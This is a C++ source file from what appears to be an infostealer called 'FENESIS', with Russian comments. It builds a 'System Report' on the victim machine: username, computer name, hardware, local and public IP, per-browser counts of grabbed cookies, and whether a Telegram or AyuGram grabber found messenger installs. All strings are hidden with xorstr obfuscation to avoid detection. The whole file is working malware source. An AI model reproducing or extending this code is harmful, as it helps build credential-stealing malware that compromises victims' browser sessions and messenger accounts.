#include "report.h"
#include "network.h"
#include "utils/utils.h"
#include <sstream>
#include "messenger/telegram_grabber.h"
#include "xorstr.h"

// --- Реализация ReportStats ---
std::map<std::string, int> ReportStats::cookieCounts;
std::mutex ReportStats::mtx;

void ReportStats::addCookies(const std::string& browserName, int count) {
    std::lock_guard<std::mutex> lock(mtx);
    // Если браузер уже есть, суммируем (актуально для профилей)
    cookieCounts[browserName] += count;
}

void ReportStats::clear() {
    std::lock_guard<std::mutex> lock(mtx);
    cookieCounts.clear();
}

std::string ReportStats::getBrowserReport() {
    std::lock_guard<std::mutex> lock(mtx);
    std::stringstream ss;

    // Элементы оформления таблицы
    const std::string branch = xorstr("\xE2\x94\x9C"); // ├
    const std::string horizontal = xorstr("\xe2\x94\x80"); // ─

    if (cookieCounts.empty()) {
        ss << branch << horizontal << xorstr(" No browsers found\n");
    }
    else {
        for (const auto& [name, count] : cookieCounts) {
            ss << branch << horizontal << xorstr(" ") << name << xorstr(": ") << count << xorstr(" cookies\n");
        }
    }
    return ss.str();
}

std::string get_messenger_status() {
    TelegramGrabber grabber;
    grabber.findTelegramProcesses();

    return std::string(xorstr("Telegram: ")) +
        (grabber.getTelegramPath().empty() ? xorstr("\xE2\x9C\x96") : xorstr("\xE2\x9C\x93")) + // ✖ или ✓
        xorstr("  AyuGram: ") +
        (grabber.getAyuGramPath().empty() ? xorstr("\xE2\x9C\x96") : xorstr("\xE2\x9C\x93")); // ✖ или ✓
}
std::string generate_compact_system_report() {
    std::stringstream ss;

    // Графика
    const std::string horizontal_line = xorstr("\xe2\x94\x80");
    const std::string vertical_line = xorstr("\xE2\x94\x82");
    const std::string top_left = xorstr("\xE2\x94\x8C");
    const std::string top_right = xorstr("\xE2\x94\x90");
    const std::string bottom_left = xorstr("\xE2\x94\x94");
    const std::string bottom_right = xorstr("\xE2\x94\x98");
    const std::string branch = xorstr("\xE2\x94\x9C");
    const std::string end_branch = xorstr("\xE2\x94\xA4");

    ss << top_left << horizontal_line << xorstr(" FENESIS - System Report ") << horizontal_line << top_right << "\n";

    // User Info
    ss << vertical_line << xorstr(" \xF0\x9F\x91\xA4 User:\n");
    ss << branch << horizontal_line << xorstr(" Username: ") << get_username() << "\n";
    ss << end_branch << horizontal_line << xorstr(" Computer: ") << get_computer_name() << "\n\n";

    // System Info
    ss << vertical_line << xorstr(" \xF0\x9F\x9B\xA0 System:\n");
    ss << branch << horizontal_line << xorstr(" OS: ") << get_windows_version() << "\n";
    ss << branch << horizontal_line << xorstr(" CPU: ") << get_cpu_info() << "\n";
    ss << branch << horizontal_line << xorstr(" GPU: ") << get_gpu_info() << "\n";
    ss << end_branch << horizontal_line << xorstr(" RAM: ") << get_ram_info() << xorstr(" MB\n\n");

    // Network
    ss << vertical_line << xorstr(" \xF0\x9F\x8C\x90 Network:\n");
    ss << branch << horizontal_line << xorstr(" Local IP: ") << get_local_ips() << "\n";
    ss << end_branch << horizontal_line << xorstr(" Public IP: ") << get_external_ip() << "\n\n";

    // --- Browsers (НОВЫЙ БЛОК) ---
    ss << vertical_line << xorstr(" \xF0\x9F\x8D\xAA Browsers Stats:\n");
    ss << ReportStats::getBrowserReport();
    ss << "\n";
    // -----------------------------

    // Messengers
    ss << vertical_line << xorstr(" \xF0\x9F\x93\xB2 Messengers:\n");
    ss << end_branch << horizontal_line << xorstr(" Status: ") << get_messenger_status() << "\n";

    ss << bottom_left << horizontal_line << horizontal_line << xorstr(" Generated: ") << get_current_time() << xorstr(" ") << horizontal_line << bottom_right << "\n";

    return ss.str();
}